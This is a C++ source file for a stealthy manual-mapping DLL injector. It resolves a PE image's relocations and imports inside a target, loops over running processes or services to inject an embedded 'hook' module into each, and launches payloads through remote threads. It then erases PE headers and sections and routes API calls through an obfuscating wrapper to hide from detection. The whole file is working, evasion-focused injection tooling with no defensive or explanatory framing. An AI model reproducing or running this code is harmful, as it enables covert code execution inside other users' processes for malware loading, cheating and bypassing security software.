#include "mapping/mapping.hpp"
#include "loader/loader.hpp"
#include "loader/hook.hpp"

auto kernel_mapper::jmp_entry(ManualMappingData* push_data) -> void
{
	BYTE* lea_base = push_data->pbase;
	auto* add_opt = &reinterpret_cast<IMAGE_NT_HEADERS*>(lea_base + reinterpret_cast<IMAGE_DOS_HEADER*>((uintptr_t)lea_base)->e_lfanew)->OptionalHeader;

	auto _LoadLibraryA = push_data->pLoadLibraryA;
	auto _GetProcAddress = push_data->pGetProcAddress;
	auto _RtlAddFunctionTable = push_data->pRtlAddFunctionTable;
	auto _DllMain = reinterpret_cast<ManualMappingData::fDLL_ENTRY_POINT>(lea_base + add_opt->AddressOfEntryPoint);

	BYTE* sub_delta = lea_base - add_opt->ImageBase;
	
	if (sub_delta && add_opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size)
	{
		auto* mov_reloc = reinterpret_cast<IMAGE_BASE_RELOCATION*>(lea_base + add_opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress);
		const auto* cmp_end = reinterpret_cast<IMAGE_BASE_RELOCATION*>(reinterpret_cast<uintptr_t>(mov_reloc) + add_opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size);

		while (mov_reloc < cmp_end && mov_reloc->SizeOfBlock)
		{
			UINT add_count = (mov_reloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
			WORD* inc_info = reinterpret_cast<WORD*>(mov_reloc + 1);

			for (UINT mov_i = 0; mov_i != add_count; ++mov_i, ++inc_info)
			{
				if (RELOC_FLAG(*inc_info))
				{
					UINT_PTR* or_patch = reinterpret_cast<UINT_PTR*>(lea_base + mov_reloc->VirtualAddress + ((*inc_info) & 0xFFF));
					*or_patch += reinterpret_cast<UINT_PTR>(sub_delta);
				}
			}
			mov_reloc = reinterpret_cast<IMAGE_BASE_RELOCATION*>(reinterpret_cast<BYTE*>(mov_reloc) + mov_reloc->SizeOfBlock);
		}
	}

	if (add_opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size)
	{
		auto* mov_import = reinterpret_cast<IMAGE_IMPORT_DESCRIPTOR*>(lea_base + add_opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress);
		
		do
		{
			if (!mov_import->Name) break;
			
			char* shl_name = reinterpret_cast<char*>(lea_base + mov_import->Name);
			HINSTANCE shr_dll = _LoadLibraryA(shl_name);

			ULONG_PTR* push_thunk = reinterpret_cast<ULONG_PTR*>(lea_base + mov_import->OriginalFirstThunk);
			ULONG_PTR* pop_func = reinterpret_cast<ULONG_PTR*>(lea_base + mov_import->FirstThunk);

			if (!push_thunk) push_thunk = pop_func;

			while (*push_thunk)
			{
				*pop_func = IMAGE_SNAP_BY_ORDINAL(*push_thunk) 
					? (ULONG_PTR)_GetProcAddress(shr_dll, reinterpret_cast<char*>(*push_thunk & 0xFFFF))
					: (ULONG_PTR)_GetProcAddress(shr_dll, reinterpret_cast<IMAGE_IMPORT_BY_NAME*>(lea_base + (*push_thunk))->Name);
				
				++push_thunk;
				++pop_func;
			}
			++mov_import;
		} while (true);
	}

	if (add_opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS].Size)
	{
		auto* mov_tls = reinterpret_cast<IMAGE_TLS_DIRECTORY*>(lea_base + add_opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS].VirtualAddress);
		auto* call_callback = reinterpret_cast<PIMAGE_TLS_CALLBACK*>(mov_tls->AddressOfCallBacks);
		
		while (call_callback && *call_callback)
		{
			(*call_callback)(lea_base, DLL_PROCESS_ATTACH, nullptr);
			++call_callback;
		}
	}

	bool xor_failed = false;

	if (push_data->SEHSupport)
	{
		auto nop_excep = add_opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
		xor_failed = (nop_excep.Size) 
			? !_RtlAddFunctionTable(
				reinterpret_cast<IMAGE_RUNTIME_FUNCTION_ENTRY*>(lea_base + nop_excep.VirtualAddress),
				nop_excep.Size / sizeof(IMAGE_RUNTIME_FUNCTION_ENTRY), (DWORD64)lea_base)
			: false;
	}

	_DllMain(lea_base, push_data->fdwReasonParam, push_data->reservedParam);

	push_data->hMod = xor_failed
		? reinterpret_cast<HINSTANCE>(0x505050)
		: reinterpret_cast<HINSTANCE>(lea_base);
}

auto kernel_mapper::allocate_routine(const std::string& path_loader) -> void
{
	const DWORD size_section = static_cast<DWORD>(sizeof(rawData));

	STARTUPINFOA mov_si = { 0 };
	PROCESS_INFORMATION mov_pi = { 0 };
	mov_si.cb = sizeof(mov_si);

	ZeroMemory(&mov_si, sizeof(mov_si));
	ZeroMemory(&mov_pi, sizeof(mov_pi));

	SafeCall(CreateProcessA)(
		nullptr, 
		const_cast<char*>(path_loader.c_str()), 
		nullptr, nullptr, 
		FALSE, 
		CREATE_SUSPENDED | CREATE_PRESERVE_CODE_AUTHZ_LEVEL, 
		nullptr, nullptr, 
		&mov_si, &mov_pi
	);

	const auto push_handle = SafeCall(OpenProcess)(PROCESS_ALL_ACCESS, FALSE, mov_pi.dwProcessId);
	
	if (!push_handle)
	{
		SafeCall(CloseHandle)(mov_pi.hThread);
		SafeCall(CloseHandle)(mov_pi.hProcess);
		return;
	}

	BYTE* mov_buffer = const_cast<BYTE*>(reinterpret_cast<const BYTE*>(rawData));

	bool alloc_success = kernel_mapper::push_module(mov_pi.hProcess, mov_buffer, size_section);
	
	if (!alloc_success)
	{
		SafeCall(TerminateProcess)(mov_pi.hProcess, 0);
	}
	
	SafeCall(CloseHandle)(mov_pi.hThread);
	SafeCall(CloseHandle)(mov_pi.hProcess);
	SafeCall(CloseHandle)(push_handle);
}

auto kernel_mapper::jmp_routine(const std::wstring& path_loader, Target jmp_type) -> void
{
	kernel_tools::get_privileges();

	std::unordered_set<DWORD> cmp_set;

	for (;;)
	{
		DWORD pop_pid = (jmp_type == Target::Process)
			? kernel_tools::requestProcess(std::string(path_loader.begin(), path_loader.end()).c_str())
			: kernel_tools::requestService(path_loader.c_str());

		if (pop_pid == 0 || cmp_set.find(pop_pid) != cmp_set.end())
		{
			std::this_thread::sleep_for(std::chrono::milliseconds(250));
			continue;
		}

		HANDLE lea_handle = SafeCall(OpenProcess)(PROCESS_ALL_ACCESS, FALSE, pop_pid);

		if (lea_handle)
		{
			const DWORD size_section = static_cast<DWORD>(sizeof(hook));
			BYTE* mov_buffer = const_cast<BYTE*>(reinterpret_cast<const BYTE*>(hook));

			kernel_mapper::push_module(lea_handle, mov_buffer, size_section);
			cmp_set.insert(pop_pid);

			SafeCall(CloseHandle)(lea_handle);
		}

		std::this_thread::sleep_for(std::chrono::milliseconds(250));
	}
}

auto kernel_mapper::push_module(HANDLE push_handle, BYTE* mov_src, SIZE_T size_block, DWORD call_flags, LPVOID ret_ptr) -> bool
{
	bool xor_header = true;
	bool xor_sections = true;
	bool xor_protect = true;
	bool test_seh = true;

	IMAGE_NT_HEADERS* add_nt = nullptr;
	IMAGE_OPTIONAL_HEADER* add_opt = nullptr;
	IMAGE_FILE_HEADER* add_file = nullptr;
	BYTE* lea_base = nullptr;

	bool valid_pe = (reinterpret_cast<IMAGE_DOS_HEADER*>(mov_src)->e_magic == 0x5A4D);
	if (!valid_pe) return false;

	add_nt = reinterpret_cast<IMAGE_NT_HEADERS*>(mov_src + reinterpret_cast<IMAGE_DOS_HEADER*>(mov_src)->e_lfanew);
	add_opt = &add_nt->OptionalHeader;
	add_file = &add_nt->FileHeader;

	if (add_file->Machine != CURRENT_ARCH) return false;

	lea_base = reinterpret_cast<BYTE*>(SafeCall(VirtualAllocEx)(push_handle, nullptr, add_opt->SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
	if (!lea_base) return false;

	DWORD sub_protect = 0;
	SafeCall(VirtualProtectEx)(push_handle, lea_base, add_opt->SizeOfImage, PAGE_EXECUTE_READWRITE, &sub_protect);

	ManualMappingData mov_data{ 0 };
	mov_data.pLoadLibraryA = SafeCall(LoadLibraryA);
	mov_data.pGetProcAddress = SafeCall(GetProcAddress);
	mov_data.pRtlAddFunctionTable = (ManualMappingData::fRtlAddFunctionTable)SafeCall(RtlAddFunctionTable);
	mov_data.pbase = lea_base;
	mov_data.fdwReasonParam = call_flags;
	mov_data.reservedParam = ret_ptr;
	mov_data.SEHSupport = test_seh;

	bool write_header = SafeCall(WriteProcessMemory)(push_handle, lea_base, mov_src, 0x1000, nullptr);
	if (!write_header)
	{
		SafeCall(VirtualFreeEx)(push_handle, lea_base, 0, MEM_RELEASE);
		return false;
	}

	IMAGE_SECTION_HEADER* inc_section = IMAGE_FIRST_SECTION(add_nt);
	
	for (UINT mov_i = 0; mov_i < add_file->NumberOfSections; ++mov_i, ++inc_section)
	{
		if (!inc_section->SizeOfRawData) continue;
		
		bool write_section = SafeCall(WriteProcessMemory)(
			push_handle, 
			lea_base + inc_section->VirtualAddress, 
			mov_src + inc_section->PointerToRawData, 
			inc_section->SizeOfRawData, 
			nullptr
		);
		
		if (!write_section)
		{
			SafeCall(VirtualFreeEx)(push_handle, lea_base, 0, MEM_RELEASE);
			return false;
		}
	}

	BYTE* alloc_param = reinterpret_cast<BYTE*>(SafeCall(VirtualAllocEx)(
		push_handle, nullptr, sizeof(ManualMappingData), 
		MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE
	));
	
	if (!alloc_param)
	{
		SafeCall(VirtualFreeEx)(push_handle, lea_base, 0, MEM_RELEASE);
		return false;
	}

	bool write_params = SafeCall(WriteProcessMemory)(push_handle, alloc_param, &mov_data, sizeof(ManualMappingData), nullptr);
	if (!write_params)
	{
		SafeCall(VirtualFreeEx)(push_handle, lea_base, 0, MEM_RELEASE);
		SafeCall(VirtualFreeEx)(push_handle, alloc_param, 0, MEM_RELEASE);
		return false;
	}

	void* nop_shell = SafeCall(VirtualAllocEx)(push_handle, nullptr, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
	if (!nop_shell)
	{
		SafeCall(VirtualFreeEx)(push_handle, lea_base, 0, MEM_RELEASE);
		SafeCall(VirtualFreeEx)(push_handle, alloc_param, 0, MEM_RELEASE);
		return false;
	}

	bool write_shell = SafeCall(WriteProcessMemory)(push_handle, nop_shell, jmp_entry, 0x1000, nullptr);
	if (!write_shell)
	{
		SafeCall(VirtualFreeEx)(push_handle, lea_base, 0, MEM_RELEASE);
		SafeCall(VirtualFreeEx)(push_handle, alloc_param, 0, MEM_RELEASE);
		SafeCall(VirtualFreeEx)(push_handle, nop_shell, 0, MEM_RELEASE);
		return false;
	}

	HANDLE call_thread = nullptr;
	NTSTATUS test_status = SafeCall(NtCreateThreadEx)(
		&call_thread, THREAD_ALL_ACCESS, nullptr, push_handle, 
		reinterpret_cast<LPTHREAD_START_ROUTINE>(nop_shell), alloc_param, 
		FALSE, 0, 0, 0, nullptr
	);
	
	if (!NT_SUCCESS(test_status) || !call_thread)
	{
		SafeCall(VirtualFreeEx)(push_handle, lea_base, 0, MEM_RELEASE);
		SafeCall(VirtualFreeEx)(push_handle, alloc_param, 0, MEM_RELEASE);
		SafeCall(VirtualFreeEx)(push_handle, nop_shell, 0, MEM_RELEASE);
		return false;
	}
	
	SafeCall(CloseHandle)(call_thread);

	HINSTANCE cmp_check = NULL;
	bool init_failed = false;
	
	while (!cmp_check && !init_failed)
	{
		DWORD ret_code = 0;
		GetExitCodeProcess(push_handle, &ret_code);
		
		if (ret_code != STILL_ACTIVE)
		{
			init_failed = true;
			break;
		}

		ManualMappingData or_data{ 0 };
		SafeCall(ReadProcessMemory)(push_handle, alloc_param, &or_data, sizeof(or_data), nullptr);
		cmp_check = or_data.hMod;

		if (cmp_check == (HINSTANCE)0x404040)
		{
			init_failed = true;
			break;
		}

		Sleep(10);
	}

	if (init_failed)
	{
		SafeCall(VirtualFreeEx)(push_handle, lea_base, 0, MEM_RELEASE);
		SafeCall(VirtualFreeEx)(push_handle, alloc_param, 0, MEM_RELEASE);
		SafeCall(VirtualFreeEx)(push_handle, nop_shell, 0, MEM_RELEASE);
		return false;
	}

	BYTE* xor_buffer = (BYTE*)malloc(1024 * 1024 * 20);
	if (!xor_buffer) return false;

	SafeCall(memset)(xor_buffer, 0, 1024 * 1024 * 20);

	if (xor_header)
	{
		SafeCall(WriteProcessMemory)(push_handle, lea_base, xor_buffer, 0x1000, nullptr);
	}

	if (xor_sections)
	{
		inc_section = IMAGE_FIRST_SECTION(add_nt);
		
		for (UINT mov_i = 0; mov_i < add_file->NumberOfSections; ++mov_i, ++inc_section)
		{
			bool should_clear = inc_section->Misc.VirtualSize && (
				(!test_seh && SafeCall(strcmp)((char*)inc_section->Name, S(".pdata")) == 0) ||
				SafeCall(strcmp)((char*)inc_section->Name, S(".rsrc")) == 0 ||
				SafeCall(strcmp)((char*)inc_section->Name, S(".reloc")) == 0
			);
			
			if (should_clear)
			{
				SafeCall(WriteProcessMemory)(
					push_handle, 
					lea_base + inc_section->VirtualAddress, 
					xor_buffer, 
					inc_section->Misc.VirtualSize, 
					nullptr
				);
			}
		}
	}

	if (xor_protect)
	{
		inc_section = IMAGE_FIRST_SECTION(add_nt);
		
		for (UINT mov_i = 0; mov_i < add_file->NumberOfSections; ++mov_i, ++inc_section)
		{
			if (!inc_section->Misc.VirtualSize) continue;
			
			DWORD and_protect = 0;
			DWORD or_protect = (inc_section->Characteristics & IMAGE_SCN_MEM_WRITE) 
				? PAGE_READWRITE 
				: (inc_section->Characteristics & IMAGE_SCN_MEM_EXECUTE) 
					? PAGE_EXECUTE_READ 
					: PAGE_READONLY;

			SafeCall(VirtualProtectEx)(
				push_handle, 
				lea_base + inc_section->VirtualAddress, 
				inc_section->Misc.VirtualSize, 
				or_protect, 
				&and_protect
			);
		}
		
		DWORD and_protect = 0;
		SafeCall(VirtualProtectEx)(
			push_handle, 
			lea_base, 
			IMAGE_FIRST_SECTION(add_nt)->VirtualAddress, 
			PAGE_READONLY, 
			&and_protect
		);
	}

	SafeCall(WriteProcessMemory)(push_handle, nop_shell, xor_buffer, 0x1000, nullptr);
	SafeCall(VirtualFreeEx)(push_handle, nop_shell, 0, MEM_RELEASE);
	SafeCall(VirtualFreeEx)(push_handle, alloc_param, 0, MEM_RELEASE);

	free(xor_buffer);
	return true;
}